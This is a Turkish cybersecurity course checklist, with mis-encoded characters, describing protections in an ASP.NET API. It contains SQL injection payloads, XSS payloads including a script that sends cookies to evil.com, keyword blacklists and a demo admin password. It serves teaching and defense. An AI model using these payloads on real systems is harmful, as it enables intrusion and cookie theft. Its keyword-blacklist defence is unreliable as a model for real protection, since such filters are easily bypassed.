# ??? Siber Güvenlik Dersi - API Güvenlik Kontrol Listesi

## ? ÝMPLEMENTE EDÝLEN GÜVENLÝK ÖNLEMLERÝ

### 1. ?? MAN-IN-THE-MIDDLE (MITM) KORUMALARI

#### Neler Yaptýk?
- ? **HTTPS Zorunluluðu**: Production'da HTTP istekleri reddediliyor
- ? **HSTS Header**: Tarayýcýya HTTPS zorunluluðunu hatýrlatýyor (1 yýl)
- ? **Certificate Transparency**: Sahte sertifika kullanýmýný zorlaþtýrýyor
- ? **Host Header Validation**: Host header injection saldýrýlarýný engelliyor
- ? **Protocol Downgrade Protection**: Eski HTTP versiyonlarýna geçiþ engelleniyor
- ? **Suspicious User-Agent Detection**: Bot/tool detection

#### Middleware:
```csharp
// AntiMitmMiddleware.cs
app.UseAntiMitm(); // Program.cs içinde
```

#### Test:
```bash
# ? HTTP ile eriþim (REDDEDÝLECEK)
curl http://localhost:5000/api/auth/health
# Sonuç: 403 Forbidden - "Güvenli baðlantý gerekli"

# ? HTTPS ile eriþim (BAÞARILI)
curl https://localhost:5001/api/auth/health
```

---

### 2. ?? SQL INJECTION KORUMALARI

#### Neler Yaptýk?
- ? **Pattern-Based Detection**: 5 farklý SQL injection pattern kontrolü
- ? **Query String Control**: URL parametrelerinde zararlý pattern arama
- ? **Request Body Control**: POST/PUT data kontrolü
- ? **URL Decode Check**: Encode edilmiþ saldýrýlarý tespit etme
- ? **Keyword Blacklist**: `UNION`, `SELECT`, `DROP`, `1=1`, `OR`, `--` gibi

#### Middleware:
```csharp
// AntiSqlInjectionMiddleware.cs
app.UseAntiSqlInjection(); // Program.cs içinde
```

#### Engellenen Saldýrýlar:
```sql
' OR '1'='1          ? Classic bypass
'; DROP TABLE users-- ? Table silme
UNION SELECT * FROM  ? Data çalma
admin'--             ? Comment injection
1=1                  ? Boolean-based
```

#### Test:
```bash
# ? SQL Injection denemesi (ENGELLENECEÝ)
curl "https://localhost:5001/api/securitydemo/sql-test?query=' OR '1'='1"
# Sonuç: 400 Bad Request - "Þüpheli SQL pattern algýlandý"
```

#### Ek Koruma:
```csharp
// UserService.cs içinde EF Core kullanýmý
// EF Core otomatik olarak parametrize sorgular oluþturur:
var user = _users.FirstOrDefault(u => u.Username == username);
// SQL: SELECT * FROM Users WHERE Username = @p0
```

---

### 3. ?? XSS (CROSS-SITE SCRIPTING) KORUMALARI

#### Neler Yaptýk?
- ? **Script Tag Detection**: `<script>` tag'lerini engelleme
- ? **Event Handler Detection**: `onclick`, `onerror`, `onload` vb.
- ? **JavaScript Protocol**: `javascript:` URL'leri
- ? **Iframe/Object/Embed**: Zararlý embed içerik
- ? **Query + Body Check**: Tüm input'larý tarama

#### Middleware:
```csharp
// AntiXssMiddleware.cs
app.UseAntiXss(); // Program.cs içinde
```

#### Engellenen Saldýrýlar:
```html
<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<iframe src="evil.com"></iframe>
javascript:alert(document.cookie)
<div onclick="stealData()">Click</div>
```

#### Test:
```bash
# ? XSS denemesi (ENGELLENECEK)
curl "https://localhost:5001/api/securitydemo/xss-test?input=<script>alert('XSS')</script>"
# Sonuç: 400 Bad Request - "Zararlý içerik algýlandý"
```

---

### 4. ?? RATE LIMITING (BRUTE FORCE / DDoS KORUMALARI)

#### Neler Yaptýk?
- ? **IP-Based Limiting**: Her IP için ayrý sayaç
- ? **Endpoint-Specific Rules**: Hassas endpoint'ler için özel limitler
- ? **Memory Cache**: In-memory rate counter
- ? **429 Status Code**: Too Many Requests

#### Kurallar:
```json
{
  "GeneralRules": [
    { "Endpoint": "*", "Period": "1m", "Limit": 30 },      // Genel limit
    { "Endpoint": "*", "Period": "1h", "Limit": 300 },     // Saatlik limit
    { "Endpoint": "POST:/api/auth/login", "Period": "1m", "Limit": 5 },    // Brute-force korumasý
    { "Endpoint": "POST:/api/auth/register", "Period": "1h", "Limit": 3 }  // Spam korumasý
  ]
}
```

#### Middleware:
```csharp
// Program.cs
builder.Services.AddInMemoryRateLimiting();
app.UseIpRateLimiting();
```

#### Test:
```bash
# 6. istekte 429 hatasý
for i in {1..6}; do
  curl -X POST https://localhost:5001/api/auth/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"wrong"}'
done
# 6. istek: 429 Too Many Requests
```

---

### 5. ?? JWT AUTHENTICATION & AUTHORIZATION

#### Neler Yaptýk?
- ? **Bearer Token**: Stateless authentication
- ? **HMAC-SHA256**: Güvenli imzalama algoritmasý
- ? **Token Expiration**: 60 dakika (yapýlandýrýlabilir)
- ? **Refresh Token**: 7 gün geçerlilik
- ? **Role-Based Authorization**: Admin, User, Moderator
- ? **Claims-Based**: UserId, Username, Email, Role

#### JWT Yapýsý:
```
Header.Payload.Signature

Header: {"alg":"HS256","typ":"JWT"}
Payload: {"sub":"1","unique_name":"admin","email":"admin@example.com","role":"Admin"}
Signature: HMACSHA256(header + payload, secretKey)
```

#### Kullaným:
```csharp
// Login
[HttpPost("login")]
var token = _jwtService.GenerateToken(user.Id, user.Username, user.Email, user.Role);

// Korumalý endpoint
[Authorize(Roles = "Admin")]
public IActionResult AdminOnly() { ... }
```

#### Test:
```bash
# 1. Token al
TOKEN=$(curl -X POST https://localhost:5001/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"Admin123"}' | jq -r '.token')

# 2. Token ile eriþim
curl https://localhost:5001/api/securedata/admin-data \
  -H "Authorization: Bearer $TOKEN"
```

---

### 6. ?? BCRYPT PASSWORD HASHING

#### Neler Yaptýk?
- ? **BCrypt.Net**: Industry-standard hashing
- ? **Auto Salt**: Her þifre için benzersiz salt
- ? **Cost Factor**: Brute-force zorlaþtýrma (default: 10)
- ? **Rainbow Table Protection**: Salt sayesinde

#### Kod:
```csharp
// UserService.cs
// Þifre hashleme
PasswordHash = BCrypt.Net.BCrypt.HashPassword(password)

// Þifre doðrulama
bool isValid = BCrypt.Net.BCrypt.Verify(password, user.PasswordHash);
```

#### Hash Örneði:
```
Input:  "Admin123"
Output: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy"
         ?    ?   ?                                                    
       Alg  Cost Salt (22 char) + Hash (31 char)
```

---

### 7. ??? SECURITY HEADERS

#### Eklenen Header'lar:
```http
X-Content-Type-Options: nosniff
  ? MIME sniffing attack korumasý

X-Frame-Options: DENY
  ? Clickjacking korumasý (iframe içine alýnamaz)

X-XSS-Protection: 1; mode=block
  ? Tarayýcý XSS filtresi aktif

Strict-Transport-Security: max-age=31536000; includeSubDomains
  ? 1 yýl boyunca sadece HTTPS (MITM korumasý)

Content-Security-Policy: default-src 'self'; script-src 'self'; ...
  ? Hangi kaynaklarýn yüklenebileceðini kontrol eder

Referrer-Policy: strict-origin-when-cross-origin
  ? Referrer bilgisi sýzdýrma korumasý

Permissions-Policy: camera=(), microphone=(), geolocation=()
  ? Tarayýcý özelliklerine eriþim kýsýtlama

Expect-CT: max-age=86400, enforce
  ? Certificate Transparency zorunluluðu
```

#### Middleware:
```csharp
// SecurityHeadersMiddleware.cs
app.UseSecurityHeaders();
```

#### Test:
```bash
curl -I https://localhost:5001/api/auth/health
# HTTP header'larýný göreceksiniz
```

---

### 8. ?? CORS POLICY

#### Neler Yaptýk?
- ? **Whitelist Origins**: Sadece belirtilen domain'ler
- ? **Credentials Support**: Cookie/Auth header desteði
- ? **Method & Header Control**: Ýzin verilen HTTP method'larý

#### Konfigürasyon:
```csharp
builder.Services.AddCors(options =>
{
    options.AddPolicy("SecurePolicy", policy =>
    {
        policy.WithOrigins("https://localhost:5001", "https://yourdomain.com")
              .AllowAnyMethod()
              .AllowAnyHeader()
              .AllowCredentials();
    });
});
```

---

### 9. ? INPUT VALIDATION

#### Neler Yaptýk?
- ? **Data Annotations**: Model seviyesinde validasyon
- ? **Required Fields**: Zorunlu alanlar
- ? **String Length**: Min/Max karakter
- ? **Email Validation**: Email format kontrolü
- ? **Regex Validation**: Þifre güçlü olma kuralý

#### Örnek:
```csharp
public class RegisterRequest
{
    [Required(ErrorMessage = "Kullanýcý adý zorunludur")]
    [StringLength(50, MinimumLength = 3)]
    public string Username { get; set; }

    [Required(ErrorMessage = "Email zorunludur")]
    [EmailAddress(ErrorMessage = "Geçerli bir email giriniz")]
    public string Email { get; set; }

    [Required(ErrorMessage = "Þifre zorunludur")]
    [StringLength(100, MinimumLength = 6)]
    [RegularExpression(@"^(?=.*[a-z])(?=.*[A-Z])(?=.*\d).+$", 
        ErrorMessage = "Þifre en az 1 büyük, 1 küçük harf ve 1 rakam içermeli")]
    public string Password { get; set; }
}
```

---

### 10. ?? LOGGING & MONITORING

#### Neler Yaptýk?
- ? **Baþarýsýz login denemeleri loglanýyor**
- ? **SQL Injection denemeleri loglanýyor**
- ? **XSS saldýrýlarý loglanýyor**
- ? **MITM denemeleri loglanýyor**
- ? **Rate limit aþýmlarý loglanýyor**

#### Kod Örnekleri:
```csharp
_logger.LogWarning("Baþarýsýz giriþ denemesi: {Username}", username);
_logger.LogWarning("SQL Injection denemesi: {QueryString}", queryString);
_logger.LogWarning("XSS saldýrý denemesi: {Path}", path);
```

---

## ?? SALDIRI SEANRYOLARÝ VE KORUMALARI

### Senaryo 1: Brute Force Login
**Saldýrý:** Saldýrgan admin þifresini tahmin etmeye çalýþýyor
**Koruma:** Rate limiting (5 deneme/dakika) + BCrypt (yavaþ hash) + Logging

### Senaryo 2: SQL Injection
**Saldýrý:** `admin' OR '1'='1`
**Koruma:** AntiSqlInjectionMiddleware + EF Core parametrize sorgular

### Senaryo 3: XSS
**Saldýrý:** `<script>document.location='evil.com?cookie='+document.cookie</script>`
**Koruma:** AntiXssMiddleware + CSP header + Output encoding

### Senaryo 4: MITM
**Saldýrý:** HTTP trafiði dinleme
**Koruma:** HTTPS zorunlu + HSTS + Certificate pinning

### Senaryo 5: DDoS
**Saldýrý:** 1000 istek/saniye
**Koruma:** Rate limiting (30 req/min) + IP blocking

---

## ?? GÜVENLÝK SKOR KARTI

| Kategori | Durum | Detay |
|----------|-------|-------|
| Authentication | ? | JWT + BCrypt |
| Authorization | ? | Role-based |
| HTTPS/TLS | ? | Zorunlu + HSTS |
| SQL Injection | ? | Middleware + EF Core |
| XSS | ? | Middleware + CSP |
| CSRF | ?? | JWT kullanýldýðý için gerekli deðil |
| Rate Limiting | ? | IP-based |
| Input Validation | ? | Data Annotations |
| Security Headers | ? | 8 header |
| CORS | ? | Whitelist |
| Logging | ? | Tüm güvenlik olaylarý |
| Password Storage | ? | BCrypt |
| Session Management | ? | Stateless JWT |

---

## ?? HIZLI TEST KOMUTLARI

```bash
# 1. Health check
curl https://localhost:5001/api/auth/health

# 2. Güvenlik özeti
curl https://localhost:5001/api/securitydemo/security-summary

# 3. SQL Injection test
curl "https://localhost:5001/api/securitydemo/sql-test?query=' OR '1'='1"

# 4. XSS test
curl "https://localhost:5001/api/securitydemo/xss-test?input=<script>alert(1)</script>"

# 5. Rate limit test
for i in {1..35}; do curl https://localhost:5001/api/securitydemo/rate-limit-test; done

# 6. JWT test
TOKEN=$(curl -s -X POST https://localhost:5001/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"Admin123"}' | jq -r '.token')
  
curl https://localhost:5001/api/securedata/admin-data \
  -H "Authorization: Bearer $TOKEN"
```

---

## ?? ÜRETÝM ÖNCESÝ KONTROL LÝSTESÝ

- [ ] SecurityDemoController'ý sil (sadece test amaçlý)
- [ ] appsettings.json'daki JWT SecretKey'i environment variable'a taþý
- [ ] AllowedHosts'u gerçek domain'le güncelle
- [ ] CORS policy'yi production domain'le sýnýrla
- [ ] Logging seviyesini Warning/Error yap
- [ ] HTTPS sertifikasý yükle (Let's Encrypt, vb.)
- [ ] WAF ekle (Cloudflare, Azure WAF)
- [ ] Health checks ekle
- [ ] Monitoring ekle (Application Insights)
- [ ] Penetration test yap

---

## ?? DERSTE GÖSTER

1. **HTTPS önemi** ? HTTP vs HTTPS farký
2. **JWT yapýsý** ? jwt.io'da decode et
3. **BCrypt** ? Ayný þifrenin farklý hash'leri
4. **SQL Injection** ? Canlý demo
5. **XSS** ? Canlý demo
6. **Rate Limiting** ? 429 hatasý göster
7. **Security Headers** ? Browser DevTools Network tab
8. **OWASP Top 10** ? Bu API hangi saldýrýlara karþý korumalý?

---

**??? Siber Güvenlik = Katmanlý Savunma (Defense in Depth)**
